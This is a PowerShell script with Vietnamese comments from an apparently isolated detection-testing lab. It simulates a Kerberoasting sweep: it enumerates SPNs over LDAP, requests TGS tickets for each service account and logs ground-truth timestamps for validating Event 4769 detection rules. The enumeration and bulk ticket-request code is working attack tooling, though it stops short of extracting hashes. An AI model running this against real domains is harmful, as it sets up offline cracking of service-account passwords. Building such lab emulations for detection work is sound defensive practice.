<#
.SYNOPSIS
    attack_kerberoast_sweep_multi_spn.ps1
    Kich ban 2D (sweep): Kerberoasting quet nhieu SPN - 1 tai khoan bi chiem (vi du BS_BacSi001) xin ve TGS
    cho tat ca tai khoan dich vu co SPN trong mien, trong mot cua so ngan.
    Day la hanh vi kerberoast dien hinh (enumerate SPN -> xin ve hang loat de crack offline).
.NOTES
    Lab co lap. MITRE: T1558.003.
    Vi sao co pha nay: lab co cac tai khoan dich vu RC4+AES (SVC_PACS_Imaging, SVC_HIS_Report, SVC_Backup_SQL,
    SVC_HIS_Database) lam dich sweep. Sweep tao ra nhieu SPN rieng biet do cung 1 client xin trong cua so -> la
    tin hieu ma SC2-V3 (value_count theo ServiceName, group-by TargetUserName) bat duoc, con HIS hop le chi xin 1 SPN.
    Khong gom SVC_LIS_Lab (ly do: README.md cung thu muc).
    Ky thuat: xin ve TGS cho tung SPN bang .NET native, khong can cong cu ngoai.
    Moi SPN sinh 1 Event 4769 tren DC01 (ServiceName = tai khoan dich vu, TargetUserName = client dang xin).
    Chi tiet: xem docs/PROVENANCE_detection_rules.md.
#>

param(
    # Nen truyen tay trong lab. Neu khong truyen, script tu quet SPN qua LDAP (ADSI):
    #   - Truy van tim SPN sinh 1644 tren DC, co the khop SC1-V4 nhung nam ngoai cua so SC1
    #     -> thanh FP gia cua SC1 (vi --match-scenario gan nham). Truyen -Spns thi khong quet LDAP, het van de nay.
    #   - Truy van nay con tra ve krbtgt (kadmin/changepw); V2 loai krbtgt nen khong lam sai so dem, nhung truyen -Spns thi khoi dinh toi.
    [string[]]$Spns = @()
)

$ErrorActionPreference = "SilentlyContinue"

$GtFile = "C:\ground_truth.csv"
if (-not (Test-Path $GtFile)) { "timestamp,scenario,phase" | Set-Content -Path $GtFile -Encoding UTF8 }

# 1. Liet ke SPN: do quet AD tim moi tai khoan user co SPN (buoc "discovery" cua kerberoast).
if (-not $Spns -or $Spns.Count -eq 0) {
    $searcher = [adsisearcher]"(&(objectCategory=user)(servicePrincipalName=*))"
    $searcher.PageSize = 200
    $null = $searcher.PropertiesToLoad.Add("serviceprincipalname")
    $found = @()
    foreach ($r in $searcher.FindAll()) {
        foreach ($spn in $r.Properties["serviceprincipalname"]) { $found += [string]$spn }
    }
    $Spns = $found | Sort-Object -Unique
}

if (-not $Spns -or $Spns.Count -eq 0) {
    Write-Warning "Khong tim duoc SPN nao. Kiem quyen doc LDAP, hoac truyen tay -Spns. Khong xin ve."
    return
}

$start = Get-Date   # chi ghi vao file khi da xin du ve
Write-Host "[*] [SC2-2D SWEEP] Kerberoast quet $($Spns.Count) SPN tu tai khoan hien tai." -ForegroundColor Cyan
Write-Host "    bat dau: $(Get-Date -Format 'o')" -ForegroundColor Yellow

Add-Type -AssemblyName System.IdentityModel
klist purge | Out-Null   # xoa ve cu de moi SPN deu sinh TGS-REQ moi (4769)
$failed = @()
foreach ($spn in $Spns) {
    try {
        $token = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $spn
        Write-Host "    + Xin ve TGS cho $spn" -ForegroundColor Gray
    } catch {
        $failed += $spn
        Write-Host "    - Khong xin duoc ve cho $spn" -ForegroundColor Red
    }
    Start-Sleep -Milliseconds 300   # giu nhip, van nam gon trong 1 cua so V3
}

$end = Get-Date
if ($failed) {
    throw "Khong xin duoc ve cho $($failed.Count)/$($Spns.Count) SPN ($($failed -join ', ')), khong ghi ground truth. Sua SPN, reset (guide muc 7.4) roi thu lai."
}
"$($start.ToString('o')),SC2-2D,START" | Add-Content -Path $GtFile
"$($end.ToString('o')),SC2-2D,END"     | Add-Content -Path $GtFile
Write-Host "    ket thuc: $(Get-Date -Format 'o')" -ForegroundColor Yellow
Write-Host "[+] [SC2-2D] Xong. DC01 -> Security -> nhieu Event 4769 cung TargetUserName, ServiceName khac nhau (= sweep)." -ForegroundColor Green
